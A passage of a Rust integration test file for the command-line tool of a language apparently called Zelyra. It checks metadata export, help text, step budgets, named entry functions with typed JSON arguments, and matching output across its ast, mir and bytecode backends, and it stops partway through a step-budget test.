use std::{
    fs,
    io::{Read, Write},
    net::{SocketAddr, TcpListener, TcpStream},
    path::{Path, PathBuf},
    process::{Child, ChildStdin, Command, Output, Stdio},
    sync::mpsc::{self, Receiver},
    thread,
    time::Duration,
};

fn binary() -> &'static Path {
    Path::new(env!("CARGO_BIN_EXE_zelyra"))
}

fn run(arguments: &[&str]) -> Output {
    Command::new(binary())
        .args(arguments)
        .output()
        .expect("zelyra binary should run")
}

struct InteractiveRun {
    child: Child,
    stdin: Option<ChildStdin>,
    output: Receiver<Vec<u8>>,
    pending: std::collections::VecDeque<u8>,
    observed: Vec<u8>,
    reader: thread::JoinHandle<()>,
}

impl InteractiveRun {
    fn spawn(arguments: &[&str]) -> Self {
        let mut child = Command::new(binary())
            .args(arguments)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()
            .expect("Zelyra should start as an interactive subprocess");
        let stdin = child.stdin.take().expect("stdin should be piped");
        let mut stdout = child.stdout.take().expect("stdout should be piped");
        let (sender, output) = mpsc::channel();
        let reader = thread::spawn(move || {
            let mut buffer = [0_u8; 512];
            loop {
                match stdout.read(&mut buffer) {
                    Ok(0) | Err(_) => break,
                    Ok(length) => {
                        if sender.send(buffer[..length].to_vec()).is_err() {
                            break;
                        }
                    }
                }
            }
        });
        Self {
            child,
            stdin: Some(stdin),
            output,
            pending: std::collections::VecDeque::new(),
            observed: Vec::new(),
            reader,
        }
    }

    fn expect(&mut self, expected: &str) {
        for expected_byte in expected.bytes() {
            while self.pending.is_empty() {
                match self.output.recv_timeout(Duration::from_secs(3)) {
                    Ok(chunk) => {
                        self.observed.extend_from_slice(&chunk);
                        self.pending.extend(chunk);
                    }
                    Err(error) => {
                        let _ = self.child.kill();
                        let status = self.child.wait().ok();
                        let mut stderr = String::new();
                        if let Some(stderr_pipe) = self.child.stderr.as_mut() {
                            let _ = stderr_pipe.read_to_string(&mut stderr);
                        }
                        panic!("timed out waiting for stdout {expected:?}: {error}; status={status:?}; stderr={stderr}");
                    }
                }
            }
            let actual = self.pending.pop_front().expect("pending byte exists");
            if actual != expected_byte {
                let _ = self.child.kill();
                panic!(
                    "stdout order differs at byte {:?}; expected {:?}, got {:?}",
                    String::from_utf8_lossy(&self.observed),
                    String::from_utf8_lossy(&[expected_byte]),
                    String::from_utf8_lossy(&[actual])
                );
            }
        }
    }

    fn send_line(&mut self, value: &str) {
        let stdin = self.stdin.as_mut().expect("stdin remains open");
        stdin
            .write_all(value.as_bytes())
            .expect("input should be written");
        stdin
            .write_all(b"\n")
            .expect("input newline should be written");
        stdin.flush().expect("input should be flushed");
    }

    fn finish(mut self, expected: &str) {
        self.stdin.take();
        let status = self.child.wait().expect("Zelyra process should exit");
        while let Ok(chunk) = self.output.recv_timeout(Duration::from_millis(100)) {
            self.observed.extend_from_slice(&chunk);
            self.pending.extend(chunk);
        }
        self.reader.join().expect("stdout reader should exit");
        assert!(
            status.success(),
            "{}
stdout: {}",
            status,
            String::from_utf8_lossy(&self.observed)
        );
        assert!(self.pending.is_empty(), "unexpected unread output bytes");
        assert_eq!(self.observed, expected.as_bytes());
    }
}

#[test]
fn reflect_exports_checked_project_metadata_deterministically_without_source_literals() {
    let source = r#"
table customers {
    id: Id primary auto
    name: String required
}

struct Customer {
    id: Id
    name: String
}

form CustomerCreate -> customers {
    fields { name }
}
page "/customers" { html { <p>Private display copy</p> } }
fn main() {}
"#;
    let (directory, path) = temporary_project_source("reflect", source);
    let run_reflect = || {
        Command::new(binary())
            .args(["reflect", path.to_str().unwrap(), "--format=json"])
            .output()
            .expect("reflect command should run")
    };
    let first = run_reflect();
    let second = run_reflect();
    assert!(
        first.status.success(),
        "{}",
        String::from_utf8_lossy(&first.stderr)
    );
    assert!(
        second.status.success(),
        "{}",
        String::from_utf8_lossy(&second.stderr)
    );
    assert_eq!(first.stdout, second.stdout);
    let json: serde_json::Value = serde_json::from_slice(&first.stdout).unwrap();
    assert_eq!(json["reflect_schema_version"], 1);
    assert_eq!(json["checked"], true);
    assert_eq!(json["tables"][0]["name"], "customers");
    assert!(json["routes"]
        .as_array()
        .unwrap()
        .iter()
        .any(|route| route["path"] == "/customers"));
    assert!(!String::from_utf8_lossy(&first.stdout).contains("Private display copy"));
    assert!(!String::from_utf8_lossy(&first.stdout).contains(directory.to_str().unwrap()));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn reflect_exports_calendar_bindings_and_their_source_locations() {
    let source = r#"
type TenantId = Id
table rooms scoped by tenant_id: TenantId {
    id: Id primary auto
    tenant_id: TenantId required
}
table appointments scoped by tenant_id: TenantId {
    id: Id primary auto
    tenant_id: TenantId required
    room: Room required
    begins_at: Timestamp required
    finishes_at: Timestamp required
    status: String(24) required default "Requested"
    states status {
        Requested -> Confirmed, Cancelled
        Confirmed -> Cancelled
        Cancelled -> final
    }
    calendar Appointments {
        resource: room
        starts_at: begins_at
        ends_at: finishes_at
        state: status
        occupying_states: [Requested, Confirmed]
    }
}
fn main() {}
"#;
    let (directory, path) = temporary_project_source("reflect-calendar", source);
    let output = Command::new(binary())
        .args(["reflect", path.to_str().unwrap(), "--format=json"])
        .output()
        .expect("reflect command should run");
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    let json: serde_json::Value = serde_json::from_slice(&output.stdout).unwrap();
    let appointment_table = json["tables"]
        .as_array()
        .unwrap()
        .iter()
        .find(|table| table["name"] == "appointments")
        .unwrap();
    assert_eq!(appointment_table["calendars"][0]["name"], "Appointments");
    assert_eq!(
        appointment_table["calendars"][0]["resource"]["field"],
        "room"
    );
    assert_eq!(
        appointment_table["calendars"][0]["occupying_states"][1]["name"],
        "Confirmed"
    );
    assert_eq!(
        appointment_table["calendars"][0]["starts_at"]["source"]["line"],
        21
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn reflect_rejects_unchecked_projects_without_emitting_a_success_document() {
    let (directory, path) = temporary_project_source("reflect-invalid", "fn main( {");
    let output = Command::new(binary())
        .args(["reflect", path.to_str().unwrap(), "--format=json"])
        .output()
        .expect("reflect command should run");
    assert!(!output.status.success());
    assert!(output.stdout.is_empty());
    assert!(String::from_utf8_lossy(&output.stderr).contains("E-PARSE-001"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn nested_cli_help_describes_database_creation_and_setup_accurately() {
    let run_german_help = |arguments: &[&str]| {
        Command::new(binary())
            .args(arguments)
            .env("ZELYRA_LANGUAGE", "de")
            .output()
            .expect("zelyra help should run")
    };
    let create = run_german_help(&["db", "create", "--help"]);
    assert!(create.status.success());
    let create_help = String::from_utf8_lossy(&create.stdout);
    assert!(create_help.contains("Gibt das geprüfte CREATE-SQL"));
    assert!(create_help.contains("verbindet sich nicht mit einer Datenbank"));
    assert!(create_help.contains("zelyra db setup main.zyl"));

    let db_setup = run_german_help(&["db", "setup", "--help"]);
    assert!(db_setup.status.success());
    assert!(String::from_utf8_lossy(&db_setup.stdout).contains("MariaDB und MySQL"));
    let db_history = run_german_help(&["db", "history", "--help"]);
    assert!(db_history.status.success());
    assert!(String::from_utf8_lossy(&db_history.stdout).contains("MySQL-Schemamigrationen"));

    let setup = run_german_help(&["setup", "--help"]);
    assert!(setup.status.success());
    let setup_help = String::from_utf8_lossy(&setup.stdout);
    assert!(setup_help.contains("--all"));
    assert!(setup_help.contains("Webadresse"));
}

#[test]
fn mysql_db_setup_hint_uses_the_declared_connection_scheme() {
    let source = r#"
database main {
    engine: mysql
    database: "zelyra_ci"
}
fn main() {}
"#;
    let (directory, path) = temporary_project_source("mysql-setup-hint", source);
    let output = Command::new(binary())
        .args(["db", "setup", path.to_str().unwrap()])
        .env_remove("DATABASE_URL")
        .env_remove("ZELYRA_DATABASE_MAIN_URL")
        .output()
        .expect("zelyra should report a missing MySQL connection");
    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("DATABASE_URL is required"));
    assert!(stderr.contains("mysql://user:<password>"), "{stderr}");
    assert!(!stderr.contains("mariadb://"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn long_binary_chain_survives_cli_project_validation_and_execution() {
    let expression = std::iter::repeat_n("1", 5_000)
        .collect::<Vec<_>>()
        .join(" + ");
    let source = format!("fn main() {{ print({expression}) }}");
    let (directory, path) = temporary_project_source("long-binary-chain", &source);
    let check = run(&["check", path.to_str().unwrap()]);
    assert!(
        check.status.success(),
        "{}",
        String::from_utf8_lossy(&check.stderr)
    );
    let execution = run(&["run", path.to_str().unwrap()]);
    assert!(
        execution.status.success(),
        "{}",
        String::from_utf8_lossy(&execution.stderr)
    );
    assert_eq!(String::from_utf8_lossy(&execution.stdout).trim(), "5000");
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_step_budget_is_opt_in_and_reports_a_controlled_runtime_error() {
    let (directory, path) = temporary_project_source("step-budget", "fn main() { loop { } }");
    let output = run(&["run", path.to_str().unwrap(), "--max-steps", "30"]);
    assert!(!output.status.success());
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("E-RUNTIME-001"));
    assert!(stderr.contains("step budget exceeded"));
    assert!(stderr.contains("main.zyl:"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn project_runtime_step_budget_limits_all_run_backends_without_cli_override() {
    let (directory, path) = temporary_project_source(
        "project-step-budget",
        "fn main() -> Int { mutable i: Int = 0 while i < 1000 { i = i + 1 } return i }",
    );
    fs::write(
        directory.join("zelyra.toml"),
        "[project]\nname = \"step-budget\"\n[runtime]\nmax_steps = 30\n",
    )
    .unwrap();

    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&["run", path.to_str().unwrap(), "--backend", backend]);
        assert!(!output.status.success(), "{backend} unexpectedly succeeded");
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(stderr.contains("E-RUNTIME-001"), "{backend}: {stderr}");
        assert!(
            stderr.contains("execution step budget exceeded (limit 30)"),
            "{backend}: {stderr}"
        );
    }

    let overridden = run(&["run", path.to_str().unwrap(), "--max-steps", "7"]);
    assert!(!overridden.status.success());
    let stderr = String::from_utf8_lossy(&overridden.stderr);
    assert!(
        stderr.contains("execution step budget exceeded (limit 7)"),
        "{stderr}"
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_step_budget_keeps_output_written_before_runtime_error() {
    let source = "fn main() { print(\"visible before failure\") loop { } }";
    let (directory, path) = temporary_project_source("step-budget-output", source);
    let output = run(&["run", path.to_str().unwrap(), "--max-steps", "30"]);
    assert!(!output.status.success());
    assert_eq!(
        String::from_utf8_lossy(&output.stdout).trim(),
        "visible before failure"
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("E-RUNTIME-001"));
    assert!(stderr.contains("step budget exceeded"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn all_execution_backends_report_the_configured_step_budget_consistently() {
    let source = "fn main() -> Int { mutable i: Int = 0 while i < 100 { i = i + 1 } return i }";
    let (directory, path) = temporary_project_source("shared-step-budget", source);
    let mut failures = Vec::new();
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&[
            "run",
            path.to_str().unwrap(),
            "--backend",
            backend,
            "--max-steps",
            "20",
        ]);
        assert!(
            !output.status.success(),
            "backend {backend} unexpectedly succeeded"
        );
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(
            stderr.contains("execution step budget exceeded (limit 20)"),
            "backend {backend}: {stderr}"
        );
        failures.push(stderr.into_owned());
    }
    assert!(failures
        .iter()
        .all(|failure| { failure.contains("execution step budget exceeded (limit 20)") }));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn reusable_csv_export_package_runs_with_matching_backend_output() {
    let entry = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../examples/business_modules/main.zyl");
    let entry = entry.to_str().unwrap();
    let checked = run(&["check", entry]);
    assert!(
        checked.status.success(),
        "{}",
        String::from_utf8_lossy(&checked.stderr)
    );

    let mut outputs = Vec::new();
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&["run", entry, "--entry", "csv_demo", "--backend", backend]);
        assert!(
            output.status.success(),
            "{backend}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        outputs.push(output.stdout);
    }
    assert_eq!(
        outputs[0],
        b"number,customer,note\nINV-1,\"Acme, Inc.\",\"Paid\nby transfer\"\n"
    );
    assert!(outputs.iter().all(|output| output == &outputs[0]));
}

#[test]
fn reusable_csv_import_package_checks_rows_on_all_execution_backends() {
    let entry = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../examples/business_modules/main.zyl");
    let entry = entry.to_str().unwrap();
    let checked = run(&["check", entry]);
    assert!(
        checked.status.success(),
        "{}",
        String::from_utf8_lossy(&checked.stderr)
    );

    let expected = b"2\nAcme GmbH\n2\ncustomer_name\nAcme GmbH\nINV-1\nCSV preview row limit must be between 0 and 100\nCSV source column is missing: missing\nCSV source column is ambiguous: number\nCSV target column names must be unique\nCSV row 2 has a different number of columns than the header\nCSV header column 2 is empty\n";
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&[
            "run",
            entry,
            "--entry",
            "csv_import_demo",
            "--backend",
            backend,
        ]);
        assert!(
            output.status.success(),
            "{backend}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(output.stdout, expected, "backend {backend}");
    }
}

#[test]
fn reusable_csv_import_package_performs_explicit_typed_conversion_on_all_backends() {
    let entry = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../examples/business_modules/main.zyl");
    let entry = entry.to_str().unwrap();
    let checked = run(&["check", entry]);
    assert!(
        checked.status.success(),
        "{}",
        String::from_utf8_lossy(&checked.stderr)
    );

    let expected = b"invoice_number\nINV-1\n2\ntrue\nempty note length 0\n12.34\nCSV row 2 column quantity: invalid integer\nCSV row 2 column amount: invalid decimal\n";
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&[
            "run",
            entry,
            "--entry",
            "csv_convert_demo",
            "--backend",
            backend,
        ]);
        assert!(
            output.status.success(),
            "{backend}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(output.stdout, expected, "backend {backend}");
    }
}

#[test]
fn reusable_csv_import_package_performs_explicit_date_time_conversion_on_all_backends() {
    let entry = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../examples/business_modules/main.zyl");
    let entry = entry.to_str().unwrap();
    let expected = b"2024-02-29\n09:15:30\nCSV row 2 column invoice_date: invalid date (expected YYYY-MM-DD)\nCSV row 2 column sent_at: invalid time (expected HH:MM:SS)\n";
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&[
            "run",
            entry,
            "--entry",
            "csv_temporal_demo",
            "--backend",
            backend,
        ]);
        assert!(
            output.status.success(),
            "{backend}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(output.stdout, expected, "backend {backend}");
    }
}

#[test]
fn reusable_billing_package_calculates_line_amounts_on_all_backends() {
    let entry = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../examples/business_modules/main.zyl");
    let entry = entry.to_str().unwrap();
    let checked = run(&["check", entry]);
    assert!(
        checked.status.success(),
        "{}",
        String::from_utf8_lossy(&checked.stderr)
    );

    let expected = b"net=0.15 tax=0.03 gross=0.18\nquote=net:50.00 tax:10.00 gross:60.00\nrounding mode must be toward_zero, floor, ceiling, half_up, or half_even\n";
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&[
            "run",
            entry,
            "--entry",
            "billing_calculation_demo",
            "--backend",
            backend,
        ]);
        assert!(
            output.status.success(),
            "{backend}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(output.stdout, expected, "backend {backend}");
    }
}

#[test]
fn run_can_invoke_an_explicit_parameterless_entry_without_running_main() {
    let source = r#"
fn main() { print("main entry") }
fn scheduled_invoice() { print("invoice task") }
"#;
    let (directory, path) = temporary_project_source("named-entry", source);
    let output = run(&[
        "run",
        path.to_str().unwrap(),
        "--entry",
        "scheduled_invoice",
    ]);
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&output.stdout).trim(),
        "invoice task"
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_rejects_missing_entries_and_requires_arguments_for_parameterized_entries() {
    let source = r#"
fn main() {}
fn takes_argument(value: Int) { print(value) }
fn generic_entry<T>() {}
"#;
    let (directory, path) = temporary_project_source("invalid-named-entry", source);
    let missing = run(&["run", path.to_str().unwrap(), "--entry", "missing"]);
    assert!(!missing.status.success());
    assert!(
        String::from_utf8_lossy(&missing.stderr).contains("entry function `missing` was not found")
    );

    let parameterized = run(&["run", path.to_str().unwrap(), "--entry", "takes_argument"]);
    assert!(!parameterized.status.success());
    assert!(String::from_utf8_lossy(&parameterized.stderr).contains("expects 1 argument(s)"));

    let generic = run(&["run", path.to_str().unwrap(), "--entry", "generic_entry"]);
    assert!(!generic.status.success());
    assert!(String::from_utf8_lossy(&generic.stderr).contains("generic type parameters"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn named_entries_accept_type_checked_json_arguments_on_each_backend() {
    let source = r#"
fn main() { print("wrong entry") }
fn scheduled_invoice(invoice_id: Int, attempt: UInt, dry_run: Bool, recipient: String) -> Int {
    print(invoice_id)
    print(attempt)
    print(dry_run)
    print(recipient)
    return 0
}
"#;
    let (directory, path) = temporary_project_source("named-entry-arguments", source);
    let args = r#"[501,2,false,"billing@example.test"]"#;
    let mut outputs = Vec::new();
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&[
            "run",
            path.to_str().unwrap(),
            "--entry",
            "scheduled_invoice",
            "--entry-args",
            args,
            "--backend",
            backend,
        ]);
        assert!(
            output.status.success(),
            "{backend}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        outputs.push(output.stdout);
    }
    assert_eq!(outputs[0], b"501\n2\nfalse\nbilling@example.test\n");
    assert_eq!(outputs[1], outputs[0]);
    assert_eq!(outputs[2], outputs[0]);
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn named_entry_arguments_reject_shape_and_type_errors_before_execution() {
    let source = r#"
fn main() {}
fn scheduled_invoice(invoice_id: Int) { print("must not run") }
"#;
    let (directory, path) = temporary_project_source("named-entry-argument-errors", source);
    for args in ["[\"501\"]", "[]", "[501,502]", "not-json"] {
        let output = run(&[
            "run",
            path.to_str().unwrap(),
            "--entry",
            "scheduled_invoice",
            "--entry-args",
            args,
        ]);
        assert!(!output.status.success(), "unexpected success for {args}");
        assert!(
            output.stdout.is_empty(),
            "entry ran for invalid arguments {args}"
        );
        assert!(String::from_utf8_lossy(&output.stderr).contains("E-CLI-001"));
    }
    let no_entry = run(&["run", path.to_str().unwrap(), "--entry-args", "[501]"]);
    assert!(!no_entry.status.success());
    assert!(String::from_utf8_lossy(&no_entry.stderr).contains("requires --entry"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn named_entry_arguments_support_aliases_options_arrays_chars_and_json() {
    let source = r#"
type BatchCount = Int
fn main() {}
fn inspect(batch: BatchCount, note: Option<String>, values: Int[], marker: Char, metadata: Json) {
    print(batch)
    match note {
        Some(text) => { print(text) }
        None => { print("no note") }
    }
    print(values[1])
    print(marker)
}
"#;
    let (directory, path) = temporary_project_source("named-entry-argument-shapes", source);
    let output = run(&[
        "run",
        path.to_str().unwrap(),
        "--entry",
        "inspect",
        "--entry-args",
        r#"[8,"ready",[3,9],"✓",{"source":"scheduler"}]"#,
    ]);
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(String::from_utf8_lossy(&output.stdout), "8\nready\n9\n✓\n");
    let no_note = run(&[
        "run",
        path.to_str().unwrap(),
        "--entry",
        "inspect",
        "--entry-args",
        r#"[8,null,[3,9],"✓",{"source":"scheduler"}]"#,
    ]);
    assert!(
        no_note.status.success(),
        "{}",
        String::from_utf8_lossy(&no_note.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&no_note.stdout),
        "8\nno note\n9\n✓\n"
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn named_entry_arguments_do_not_erase_nominal_database_id_types() {
    let source = r#"
type OrderId = Id
fn main() {}
fn inspect(order_id: OrderId) { print("must not run") }
"#;
    let (directory, path) = temporary_project_source("named-entry-nominal-id", source);
    let output = run(&[
        "run",
        path.to_str().unwrap(),
        "--entry",
        "inspect",
        "--entry-args",
        "[501]",
    ]);
    assert!(!output.status.success());
    assert!(output.stdout.is_empty());
    assert!(String::from_utf8_lossy(&output.stderr).contains("E-CLI-001"));
    assert!(String::from_utf8_lossy(&output.stderr).contains("Id"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn named_entry_preserves_output_and_honors_step_budget() {
    let source = r#"
fn main() { print("wrong entry") }
fn limited_job() {
    print("job started")
    loop { }
}
"#;
    let (directory, path) = temporary_project_source("named-entry-budget", source);
    let output = run(&[
        "run",
        path.to_str().unwrap(),
        "--entry",
        "limited_job",
        "--max-steps",
        "30",
    ]);
    assert!(!output.status.success());
    assert_eq!(
        String::from_utf8_lossy(&output.stdout).trim(),
        "job started"
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("E-RUNTIME-001"));
    assert!(stderr.contains("step budget exceeded"));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn named_entry_maps_result_errors_and_integer_exit_codes_to_process_status() {
    let source = r#"
fn main() {}
fn failed_job() -> Result<Int, String> { return Err("invoice job failed") }
fn exit_job() -> Int { return 7 }
"#;
    let (directory, path) = temporary_project_source("named-entry-status", source);
    let failed = run(&["run", path.to_str().unwrap(), "--entry", "failed_job"]);
    assert_eq!(failed.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&failed.stderr).contains("entry function returned Err"));
    assert!(String::from_utf8_lossy(&failed.stderr).contains("returned Err"));
    assert!(String::from_utf8_lossy(&failed.stderr).contains("invoice job failed"));

    let failed_mir = run(&[
        "run",
        path.to_str().unwrap(),
        "--entry",
        "failed_job",
        "--backend",
        "mir",
    ]);
    assert_eq!(failed_mir.status.code(), Some(1));
    let failed_mir_stderr = String::from_utf8_lossy(&failed_mir.stderr);
    assert!(failed_mir_stderr.contains("returned Err"));
    assert!(failed_mir_stderr.contains("invoice job failed"));

    let exit = run(&["run", path.to_str().unwrap(), "--entry", "exit_job"]);
    assert_eq!(exit.status.code(), Some(7));
    let exit_mir = run(&[
        "run",
        path.to_str().unwrap(),
        "--entry",
        "exit_job",
        "--backend",
        "mir",
    ]);
    assert_eq!(exit_mir.status.code(), exit.status.code());
    let exit_bytecode = run(&[
        "run",
        path.to_str().unwrap(),
        "--entry",
        "exit_job",
        "--backend",
        "bytecode",
    ]);
    assert_eq!(exit_bytecode.status.code(), exit.status.code());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_mir_backend_is_opt_in_and_matches_ast_exit_code_for_supported_programs() {
    let source = "fn main() -> Int { return 7 }";
    let (directory, path) = temporary_project_source("mir-backend", source);
    let ast = run(&["run", path.to_str().unwrap(), "--backend", "ast"]);
    let mir = run(&["run", path.to_str().unwrap(), "--backend", "mir"]);
    assert_eq!(ast.status.code(), Some(7));
    assert_eq!(mir.status.code(), ast.status.code());
    assert!(mir.stdout.is_empty());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_mir_backend_honors_the_configured_step_budget() {
    let source = "fn main() { print(\"before budget\") loop { } }";
    let (directory, path) = temporary_project_source("mir-budget", source);
    let output = run(&[
        "run",
        path.to_str().unwrap(),
        "--backend",
        "mir",
        "--max-steps",
        "30",
    ]);
    assert!(!output.status.success());
    assert_eq!(
        String::from_utf8_lossy(&output.stdout).trim(),
        "before budget"
    );
    assert!(
        String::from_utf8_lossy(&output.stderr).contains("step budget exceeded"),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_mir_backend_print_output_matches_ast() {
    let source = "fn main() { print(42) }";
    let (directory, path) = temporary_project_source("print-output", source);
    let ast = run(&["run", path.to_str().unwrap(), "--backend", "ast"]);
    assert!(ast.status.success());

    let mir = run(&["run", path.to_str().unwrap(), "--backend", "mir"]);
    assert!(mir.status.success());
    assert_eq!(
        String::from_utf8_lossy(&mir.stdout),
        String::from_utf8_lossy(&ast.stdout)
    );
    let bytecode = run(&["run", path.to_str().unwrap(), "--backend", "bytecode"]);
    assert!(
        bytecode.status.success(),
        "{}",
        String::from_utf8_lossy(&bytecode.stderr)
    );
    assert_eq!(
        String::from_utf8_lossy(&bytecode.stdout),
        String::from_utf8_lossy(&ast.stdout)
    );
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_mir_constant_folding_is_explicit_and_matches_ast_output() {
    let source = "fn main() { print((2 + 3) * 4) }";
    let (directory, path) = temporary_project_source("mir-constant-folding", source);
    let ast = run(&["run", path.to_str().unwrap(), "--backend", "ast"]);
    let optimized = run(&[
        "run",
        path.to_str().unwrap(),
        "--backend",
        "mir",
        "--optimize-mir",
    ]);
    assert!(ast.status.success());
    assert!(
        optimized.status.success(),
        "{}",
        String::from_utf8_lossy(&optimized.stderr)
    );
    assert_eq!(optimized.stdout, ast.stdout);
    assert_eq!(String::from_utf8_lossy(&optimized.stdout).trim(), "20");

    let without_mir = run(&["run", path.to_str().unwrap(), "--optimize-mir"]);
    assert_eq!(without_mir.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&without_mir.stderr).contains("requires --backend mir"));

    let bytecode = run(&[
        "run",
        path.to_str().unwrap(),
        "--backend",
        "bytecode",
        "--optimize-mir",
    ]);
    assert_eq!(bytecode.status.code(), Some(2));
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_bytecode_backend_matches_ast_exit_code_for_supported_programs() {
    let source = "fn main() -> Int { return 7 }";
    let (directory, path) = temporary_project_source("bytecode-backend", source);
    let ast = run(&["run", path.to_str().unwrap(), "--backend", "ast"]);
    let bytecode = run(&["run", path.to_str().unwrap(), "--backend", "bytecode"]);
    assert_eq!(ast.status.code(), Some(7));
    assert_eq!(bytecode.status.code(), ast.status.code());
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_bytecode_backend_matches_ast_for_stored_capturing_closures() {
    let source = r#"
fn make_adder(base: Int) -> Function<(Int) -> Int> {
    mutable offset = base
    callback: Function<(Int) -> Int> = |value| value + offset
    offset = offset + 100
    return callback
}
fn apply(values: Int[], callback: Function<(Int) -> Int>) -> Int[] {
    return values |> map(callback)
}
fn main() {
    add = make_adder(20)
    values = apply([2, 3], add)
    print(values[0] + values[1])
}
"#;
    let (directory, path) = temporary_project_source("bytecode-stored-closure", source);
    let ast = run(&["run", path.to_str().unwrap(), "--backend", "ast"]);
    let bytecode = run(&["run", path.to_str().unwrap(), "--backend", "bytecode"]);
    assert!(
        ast.status.success(),
        "{}",
        String::from_utf8_lossy(&ast.stderr)
    );
    assert!(
        bytecode.status.success(),
        "{}",
        String::from_utf8_lossy(&bytecode.stderr)
    );
    assert_eq!(bytecode.stdout, ast.stdout);
    assert_eq!(String::from_utf8_lossy(&bytecode.stdout).trim(), "45");
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_bytecode_parallel_await_matches_ast_values_and_output_order() {
    let source = r#"
fn load(value: Int) -> Int {
    print(value)
    return value * 2
}
fn main() -> Int {
    mutable existing = 5
    parallel {
        first = await load(existing)
        existing = await load(3)
    }
    print(first + existing)
    return 0
}
"#;
    let (directory, path) = temporary_project_source("bytecode-parallel", source);
    let ast = run(&["run", path.to_str().unwrap(), "--backend", "ast"]);
    assert!(
        ast.status.success(),
        "{}",
        String::from_utf8_lossy(&ast.stderr)
    );
    let mir = run(&["run", path.to_str().unwrap(), "--backend", "mir"]);
    assert!(
        mir.status.success(),
        "{}",
        String::from_utf8_lossy(&mir.stderr)
    );
    let bytecode = run(&["run", path.to_str().unwrap(), "--backend", "bytecode"]);
    assert!(
        bytecode.status.success(),
        "{}",
        String::from_utf8_lossy(&bytecode.stderr)
    );
    assert_eq!(mir.stdout, ast.stdout);
    assert_eq!(bytecode.stdout, ast.stdout);
    assert_eq!(String::from_utf8_lossy(&ast.stdout), "5\n3\n16\n");
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_parallel_output_order_survives_runtime_errors_across_backends() {
    let source = r#"
fn left_branch() -> Int { print("first branch") return 1 }
fn right_branch() -> Int {
    print("second branch")
    assert(false, "parallel branch failed")
    return 0
}
fn main() {
    parallel {
        left = await left_branch()
        right = await right_branch()
    }
}
"#;
    let (directory, path) = temporary_project_source("parallel-output-error", source);
    for backend in ["ast", "mir", "bytecode"] {
        let output = run(&["run", path.to_str().unwrap(), "--backend", backend]);
        assert!(!output.status.success(), "{backend} unexpectedly succeeded");
        assert_eq!(
            String::from_utf8_lossy(&output.stdout),
            "first branch\nsecond branch\n",
            "{backend} dropped or reordered output written before a parallel runtime error"
        );
        assert!(
            String::from_utf8_lossy(&output.stderr).contains("parallel branch failed"),
            "{backend} did not report the branch error: {}",
            String::from_utf8_lossy(&output.stderr)
        );
    }
    fs::remove_dir_all(directory).unwrap();
}

#[test]
fn run_bytecode_backend_honors_the_configured_step_budget() {
    let source = "fn main() -> Int { print(\"before budget\") mutable value: Int = 0 while value < 1000 { value = value + 1 } return value }";
    let (directory, path) = temporary_project_source("bytecode-budget", source);
    let output = run(&[
        "run",
        path.to_str().unwrap(),
        "--backend",
        "bytecode",
        "--max-steps",
        "30",
    ]);
    assert!(!output.status.success());
    assert_eq!(
        String::from_utf8_lossy(&output.stdout).trim(),
        "before budget"
    );
    assert!(
